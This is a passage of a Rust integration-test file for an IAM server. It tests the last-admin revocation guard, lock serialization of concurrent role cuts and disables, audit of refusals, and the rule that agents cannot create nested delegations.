// the same advisory-lock critical section as the disable, so no removal path
// — alone or racing another — can leave zero enabled org-admins.
// ---------------------------------------------------------------------------

/// The role-revocation path rides the same last-admin guard as the disable:
/// revoking org-admin from the last enabled org-admin is a 409, audited as a
/// deny naming the rule, and the role stays — the organization can never
/// administer itself away. Other roles of the same principal are untouched
/// by the guard.
#[tokio::test]
async fn the_last_enabled_org_admins_role_is_never_revoked() -> TestResult {
    let (api, admin) = start_api().await?;

    // A non-admin role of the last admin revokes freely: the guard fires
    // only on the org-admin cut.
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        admin.principal_id,
        &["operator"],
        &[],
    )
    .await?;
    assert_eq!(status, 200, "the grant lands: {body}");
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        admin.principal_id,
        &[],
        &["operator"],
    )
    .await?;
    assert_eq!(
        status, 200,
        "a non-admin role of the last admin revokes: {body}"
    );
    assert_eq!(
        body["roles"],
        json!(["org-admin"]),
        "the admin role stands: {body}"
    );

    // The lockout cut: the sole enabled org-admin revokes its own role —
    // refused, audited, and nothing moved.
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        admin.principal_id,
        &[],
        &["org-admin"],
    )
    .await?;
    assert_eq!(status, 409, "the last admin's role never falls: {body}");
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("last enabled org-admin"),
        "the refusal names the rule: {body}"
    );
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.role.assign"
                && entry["principal_id"].as_str() == Some(admin.principal_id.to_string().as_str())
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains("last enabled org-admin"))),
        "the refusal is audited, naming the rule: {page}"
    );

    // Nothing moved: the role is still held, fresh — this very read is
    // org-admin-only, so the surviving role proves itself.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the role survived the refused cut");
    let store = store_of(&api).await?;
    assert_eq!(
        store.roles(admin.principal_id).await?,
        vec!["org-admin".to_string()],
        "the store holds exactly the admin role"
    );
    Ok(())
}

/// With a second enabled org-admin standing, the revocation is a normal cut:
/// 200, the fresh post-write roles, the revocation audited — and the absent
/// role replays as idempotent successes, never errors.
#[tokio::test]
async fn a_second_enabled_admin_permits_the_org_admin_revocation() -> TestResult {
    let (api, admin) = start_api().await?;
    let deputy = create_user(
        &api,
        &admin,
        "deputy-roles",
        "pw-deputy-roles",
        &["org-admin"],
        &[],
    )
    .await?;

    // The second-to-last cut lands: fresh roles, the revocation audited.
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        deputy.principal_id,
        &[],
        &["org-admin"],
    )
    .await?;
    assert_eq!(
        status, 200,
        "a fellow admin standing, the role falls: {body}"
    );
    assert_eq!(
        body["roles"],
        json!([]),
        "the fresh post-write state: {body}"
    );
    let page = audit_of_kind(&api, &admin, "revoked").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.role.assign"
                && entry["reason"].as_str().is_some_and(|reason| {
                    reason.contains("org-admin") && reason.contains("revoked")
                })),
        "the revocation is audited: {page}"
    );

    // The cut bites at the next decision: the deputy's token fails the
    // org-admin arm.
    let response = api
        .client(&deputy)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the revoked role denies the very next request"
    );

    // The absent-role replay is an idempotent success — on the deputy who
    // just lost it, and on a plain user who never held it.
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        deputy.principal_id,
        &[],
        &["org-admin"],
    )
    .await?;
    assert_eq!(
        status, 200,
        "re-revoking an absent role is a no-op success: {body}"
    );
    let ada = create_user(
        &api,
        &admin,
        "ada-roles",
        "pw-ada-roles",
        &["operator"],
        &[],
    )
    .await?;
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &[],
        &["org-admin"],
    )
    .await?;
    assert_eq!(
        status, 200,
        "revoking org-admin from a non-admin is a no-op success: {body}"
    );
    assert_eq!(body["roles"], json!(["operator"]), "nothing moved: {body}");

    // The admin never fell: exactly one enabled org-admin stands beside the
    // fallen deputy.
    let store = store_of(&api).await?;
    assert_eq!(
        store.enabled_org_admins_beside(deputy.principal_id).await?,
        1,
        "the admin stands beside the fallen deputy"
    );
    Ok(())
}

/// A request carrying both a grant and the forbidden revocation: the grant
/// lands and is audited, the revocation is refused with the 409 — no
/// requested role is silently lost, and the admin count never moves.
#[tokio::test]
async fn a_grant_beside_a_refused_revocation_still_lands() -> TestResult {
    let (api, admin) = start_api().await?;
    let (status, body) = assign_roles(
        &api,
        &api.client(&admin),
        admin.principal_id,
        &["operator"],
        &["org-admin"],
    )
    .await?;
    assert_eq!(status, 409, "the revocation half is refused: {body}");
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("last enabled org-admin"),
        "the refusal names the rule: {body}"
    );

    // The grant half committed and is audited — the caller loses nothing it
    // asked for, and the admin role stands.
    let store = store_of(&api).await?;
    let roles = store.roles(admin.principal_id).await?;
    assert!(
        roles.iter().any(|role| role == "operator") && roles.iter().any(|role| role == "org-admin"),
        "the grant landed and the admin role survived: {roles:?}"
    );
    let page = audit_of_kind(&api, &admin, "allow").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.role.assign"
                && entry["reason"].as_str().is_some_and(|reason| {
                    reason.contains("operator") && reason.contains("granted")
                })),
        "the grant half is audited: {page}"
    );
    Ok(())
}

/// Two org-admins concurrently revoking each other's org-admin role: the
/// shared critical section serializes the cuts — one lands, the other is
/// refused (the last-admin 409 when it passed the guard before the winner
/// committed, the fail-closed 403 when its own role was already gone), and
/// exactly one enabled org-admin remains.
#[tokio::test]
async fn concurrent_role_revocations_of_the_last_two_admins_serialize() -> TestResult {
    let (api, admin) = start_api().await?;
    let deputy = create_user(
        &api,
        &admin,
        "deputy-revoke-race",
        "pw-deputy-revoke-race",
        &["org-admin"],
        &[],
    )
    .await?;

    // The two cuts, fired concurrently: each admin revokes the other's role.
    let admin_client = api.client(&admin);
    let deputy_client = api.client(&deputy);
    let admin_cuts_deputy = assign_roles(
        &api,
        &admin_client,
        deputy.principal_id,
        &[],
        &["org-admin"],
    );
    let deputy_cuts_admin = assign_roles(
        &api,
        &deputy_client,
        admin.principal_id,
        &[],
        &["org-admin"],
    );
    let (res_a, res_b) = tokio::join!(admin_cuts_deputy, deputy_cuts_admin);
    let ((status_a, body_a), (status_b, body_b)) = (res_a?, res_b?);
    // Exactly one cut lands (200) — the lock serializes, so never
    // 200+200 and never a 500. The loser meets one of the two documented
    // refusals, depending on where the race catches it: the 409
    // "last enabled org-admin" when it passed the guard while both
    // admins still held the role and entered the critical section after
    // the winner committed, or the fail-closed 403 "no policy permits"
    // when its own role was already revoked and the guard denies before
    // the handler ever runs.
    let (refused_status, refused) = match (status_a, status_b) {
        (200, other) if other != 200 => (other, &body_b),
        (other, 200) if other != 200 => (other, &body_a),
        _ => {
            return Err(
                format!("exactly one cut lands: {status_a} {status_b} {body_a} {body_b}").into(),
            );
        }
    };
    let reason = refused["error"].as_str().unwrap_or_default();
    match refused_status {
        409 => assert!(
            reason.contains("last enabled org-admin"),
            "the 409 names the last-admin rule: {refused}"
        ),
        403 => assert!(
            reason.contains("no policy permits"),
            "the 403 is the fail-closed role denial: {refused}"
        ),
        other => {
            return Err(format!("an undocumented refusal answered: {other} {refused}").into());
        }
    }
    // The winner answers the target's fresh roles — empty.
    let winner_body = if status_a == 200 { &body_a } else { &body_b };
    assert_eq!(
        winner_body["roles"],
        json!([]),
        "the winner answers the target's fresh roles: {winner_body}"
    );

    // Whichever way the race went: exactly one enabled org-admin stands —
    // the beside-counts sum to one exactly then.
    let store = store_of(&api).await?;
    let standing = store.enabled_org_admins_beside(admin.principal_id).await?
        + store.enabled_org_admins_beside(deputy.principal_id).await?;
    assert_eq!(standing, 1, "exactly one enabled org-admin remains");

    // The refusal is audited as a deny naming ITS rule — the last-admin
    // count or the fail-closed role denial — read through the SURVIVOR's
    // token: the loser's token fails the org-admin arm from its next
    // decision, so only the one who still stands can read the trail.
    // Deterministic in either lock order.
    let admin_row = store
        .principal(admin.principal_id)
        .await?
        .expect("the admin exists");
    let admin_stands = admin_row
        .roles
        .unwrap_or_default()
        .iter()
        .any(|role| role == "org-admin");
    let survivor = if admin_stands { &admin } else { &deputy };
    let expected_reason = if refused_status == 409 {
        "last enabled org-admin"
    } else {
        "no policy permits"
    };
    let page = audit_of_kind(&api, survivor, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.role.assign"
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains(expected_reason))),
        "the refusal is on the trail naming its rule ({expected_reason}): {page}"
    );
    Ok(())
}

/// The mixed race: one admin disables the deputy while the deputy revokes
/// the admin's org-admin role. The one lock serializes both paths — one cut
/// lands, the other is refused by the last-admin 409 or fails closed at the
/// guard (403: the caller was disabled or lost the role first), and exactly
/// one enabled org-admin remains.
#[tokio::test]
async fn a_role_revocation_and_a_disable_serialize_on_the_same_section() -> TestResult {
    let (api, admin) = start_api().await?;
    let deputy = create_user(
        &api,
        &admin,
        "deputy-mixed-race",
        "pw-deputy-mixed-race",
        &["org-admin"],
        &[],
    )
    .await?;

    // The two cuts, fired concurrently, on different paths: the admin
    // disables the deputy, the deputy revokes the admin's role.
    let admin_client = api.client(&admin);
    let deputy_client = api.client(&deputy);
    let admin_disables_deputy = lifecycle(&api, &admin_client, deputy.principal_id, "disable");
    let deputy_revokes_admin = assign_roles(
        &api,
        &deputy_client,
        admin.principal_id,
        &[],
        &["org-admin"],
    );
    let (res_a, res_b) = tokio::join!(admin_disables_deputy, deputy_revokes_admin);
    let ((disable_status, disable_body), (revoke_status, revoke_body)) = (res_a?, res_b?);
    // Exactly one cut lands (200), never 200+200 and never a 500 — the two
    // paths share the one critical section, so the second entrant always
    // sees the winner's committed write. The loser meets the last-admin 409
    // inside the section, or the fail-closed guard 403 when its own cut
    // committed first (the caller disabled, or the caller role-less).
    let (refused_status, refused, refused_action) = match (disable_status, revoke_status) {
        (200, other) if other != 200 => (other, &revoke_body, "iam.role.assign"),
        (other, 200) if other != 200 => (other, &disable_body, "iam.principal.disable"),
        _ => {
            return Err(format!(
                "exactly one cut lands: {disable_status} {revoke_status} {disable_body} {revoke_body}"
            )
            .into());
        }
    };
    let reason = refused["error"].as_str().unwrap_or_default();
    match refused_status {
        409 => assert!(
            reason.contains("last enabled org-admin"),
            "the 409 names the last-admin rule: {refused}"
        ),
        403 => assert!(
            reason.contains("the principal is disabled") || reason.contains("no policy permits"),
            "the 403 is the fail-closed disabled or role denial: {refused}"
        ),
        other => {
            return Err(format!("an undocumented refusal answered: {other} {refused}").into());
        }
    }

    // Whichever path won, in whichever order: exactly one enabled
    // org-admin stands — the beside-counts sum to one exactly then.
    let store = store_of(&api).await?;
    let standing = store.enabled_org_admins_beside(admin.principal_id).await?
        + store.enabled_org_admins_beside(deputy.principal_id).await?;
    assert_eq!(standing, 1, "exactly one enabled org-admin remains");

    // The refusal is audited as a deny naming ITS rule, read through the
    // SURVIVOR's token — the one principal still an enabled org-admin,
    // whoever the race left standing.
    let admin_row = store
        .principal(admin.principal_id)
        .await?
        .expect("the admin exists");
    let admin_stands = !admin_row.disabled
        && admin_row
            .roles
            .unwrap_or_default()
            .iter()
            .any(|role| role == "org-admin");
    let survivor = if admin_stands { &admin } else { &deputy };
    let expected_reason = if refused_status == 409 {
        "last enabled org-admin"
    } else if reason.contains("the principal is disabled") {
        "the principal is disabled"
    } else {
        "no policy permits"
    };
    let page = audit_of_kind(&api, survivor, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == refused_action
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains(expected_reason))),
        "the refusal is on the trail naming its rule ({expected_reason}): {page}"
    );
    Ok(())
}

/// The mechanism proof of the shared critical section, deterministic: while
/// the advisory lock is held by another transaction, a guarded role
/// revocation cannot proceed; the moment the holder releases (rollback),
/// the revocation completes. The same section the disable takes, shown at
/// the store level where it lives.
#[tokio::test]
async fn the_role_revocation_critical_section_holds_until_the_lock_releases() -> TestResult {
    let (api, admin) = start_api().await?;
    let victim = create_user(
        &api,
        &admin,
        "victim-revoke-lock",
        "pw-victim-revoke-lock",
        &["operator"],
        &[],
    )
    .await?;
    let store = store_of(&api).await?;

    // Hold the critical section from a second connection: the transaction
    // stays open, so the transaction-scoped lock stays held.
    let holder_pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let mut holder = holder_pool.begin().await?;
    sqlx::query("SELECT pg_advisory_xact_lock($1)")
        .bind(aioverload_iam_server::db::LAST_ADMIN_LOCK_KEY)
        .execute(&mut *holder)
        .await?;

    // The guarded revocation blocks on the section, it cannot complete.
    let revoke = tokio::spawn({
        let store = store.clone();
        async move {
            store
                .revoke_roles_guarded(victim.principal_id, &["operator".to_string()])
                .await
        }
    });
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert!(
        !revoke.is_finished(),
        "the revocation waits for the critical section"
    );

    // Release (the rollback drops the transaction-scoped lock): the
    // revocation completes and the role falls.
    drop(holder);
    let outcome = tokio::time::timeout(Duration::from_secs(5), revoke).await??;
    assert_eq!(
        outcome?,
        aioverload_iam_server::db::GuardedRoleRevoke::Revoked,
        "the revocation completes once the section releases"
    );
    let roles = store.roles(victim.principal_id).await?;
    assert!(roles.is_empty(), "the victim lost the role: {roles:?}");
    Ok(())
}

// ---------------------------------------------------------------------------
// ADR-0030 — a v0 delegation has exactly one level: an agent never delegates.
// ---------------------------------------------------------------------------

/// A real agent — minted through a real delegation — is refused at
/// `POST /v0/delegations` with an audited 400 naming the single-level rule,
/// and no row is created (neither the delegation nor the nested agent
/// principal). Human and machine delegators are unchanged: their delegations
/// keep exactly their granted scopes.
#[tokio::test]
async fn an_agent_cannot_be_a_delegator_the_single_level_rule() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-single-level",
        "pw-ada-single-level",
        &[],
        &["events.sandbox", "events.audit"],
    )
    .await?;
    let (agent_token, delegation_id, agent_id) =
        mint_delegation_full(&api, &ada, "ada-single-level-agent", &["events.sandbox"]).await?;

    // The agent tries to mint a delegation of its own.
    let client = agent_client(&agent_token)?;
    let response = client
        .post(format!("{}/v0/delegations", api.base))
        .json(&json!({
            "agent_name": "nested-agent",
            "scopes": [],
            "ttl_seconds": 600,
        }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        400,
        "an agent is never a delegator in v0"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("exactly one level"),
        "the refusal names the single-level rule: {body}"
    );

    // The refusal is audited as a deny by the agent, naming the rule.
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.delegation.create"
                && entry["principal_id"].as_str() == Some(agent_id.to_string().as_str())
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains("exactly one level"))),
        "the refusal is audited, naming the rule: {page}"
    );

    // No row was created: neither the delegation nor the nested principal.
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let (delegations,): (i64,) =
        sqlx::query_as("SELECT count(*) FROM delegations WHERE delegator_id = $1")
            .bind(agent_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(delegations, 0, "no delegation row was created");
    let (principals,): (i64,) =
        sqlx::query_as("SELECT count(*) FROM principals WHERE name = 'nested-agent'")
            .fetch_one(&pool)
            .await?;
    assert_eq!(principals, 0, "no nested agent principal was created");

    // A human delegator is unchanged: the live delegation keeps exactly its
    // granted scopes.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{delegation_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox"]),
        "the human delegation keeps exactly its granted scopes: {body}"
    );

    // A machine delegator is unchanged too: the mint succeeds and the
    // introspection carries exactly the granted subset.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({
            "kind": "machine",
            "name": "single-level-worker",
            "scopes": ["events.run", "events.audit"],
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the machine must be created");
    let machine_id: Uuid = response.json::<Value>().await?["id"]
        .as_str()
        .expect("the id")
        .parse()?;
    let key = create_api_key(&api, &admin, machine_id, "single-level-worker-key").await?;
    let (status, body) = exchange_key(&api, &key, None).await?;
    assert_eq!(status, 200, "the machine's key exchanges: {body}");
    let machine = Token {
        token: body["token"].as_str().expect("the token").to_string(),
        principal_id: machine_id,
    };
    let (_, machine_delegation_id, _) =
        mint_delegation_full(&api, &machine, "single-level-worker-agent", &["events.run"]).await?;
    let response = api
        .client(&admin)
        .get(format!(
            "{}/v0/delegations/{machine_delegation_id}",
            api.base
        ))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!(["events.run"]),
        "the machine delegation keeps exactly its granted scopes: {body}"
    );
    Ok(())
}

/// A legacy agent-delegator row — planted directly in SQL, since the v0
/// surface refuses to mint one — narrows to the EMPTY scope set on every
/// read: the introspection (`delegation_introspect.sql`), the agent's fresh
/// principal record (`principal_get.sql`) and the chained exchange
/// (`delegation_get.sql`, the guard's chain-check read). Fail closed, never
/// the agent delegator's raw delegation scopes.
#[tokio::test]
async fn a_legacy_agent_delegator_row_narrows_to_the_empty_scope_set() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-legacy",
        "pw-ada-legacy",
        &[],
        &["events.sandbox", "events.audit"],
    )
    .await?;
    // The real chain's first level: ada -> agent B, granting one scope.
    let (_, human_delegation_id, agent_b) =
        mint_delegation_full(&api, &ada, "ada-legacy-agent-b", &["events.sandbox"]).await?;

    // The legacy rows, planted directly: an agent principal C and a
    // delegation B -> C granting a scope B genuinely holds — so the empty
    // reads below prove the RULE, not an empty intersection.
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let agent_c = Uuid::now_v7();
    sqlx::query("INSERT INTO principals (id, kind, name) VALUES ($1, 'agent', 'legacy-agent-c')")
        .bind(agent_c)
        .execute(&pool)
        .await?;
    let legacy_id = Uuid::now_v7();
    sqlx::query(
        "INSERT INTO delegations (id, agent_id, delegator_id, scopes, expires_at) \
         VALUES ($1, $2, $3, $4, now() + interval '1 hour')",
    )
    .bind(legacy_id)
    .bind(agent_c)
    .bind(agent_b)
    .bind(&["events.sandbox".to_string()])
    .execute(&pool)
    .await?;

    // The introspection reads the empty set.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/delegations/{legacy_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!([]),
        "a legacy agent-delegator row grants nothing: {body}"
    );

    // The legacy agent's fresh principal record too.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/principals/{agent_c}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let detail: Value = response.json().await?;
    assert_eq!(
        detail["scopes"],
        json!([]),
        "the legacy agent's fresh record carries no scope: {detail}"
    );

    // The chained exchange — the guard's delegation read — mints a token
    // carrying the empty set.
    let key = create_api_key(&api, &admin, agent_c, "legacy-agent-c-key").await?;
    let (status, body) = exchange_key(&api, &key, Some(legacy_id)).await?;
    assert_eq!(status, 200, "the chained exchange still answers: {body}");
    assert_eq!(
        body["scopes"],
        json!([]),
        "the chained token carries the empty set: {body}"
    );

    // The human-delegator delegation of the same chain is untouched: it
    // keeps exactly its granted scope.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/delegations/{human_delegation_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox"]),
        "the human-delegator delegation keeps exactly its scopes: {body}"
    );
    Ok(())
}
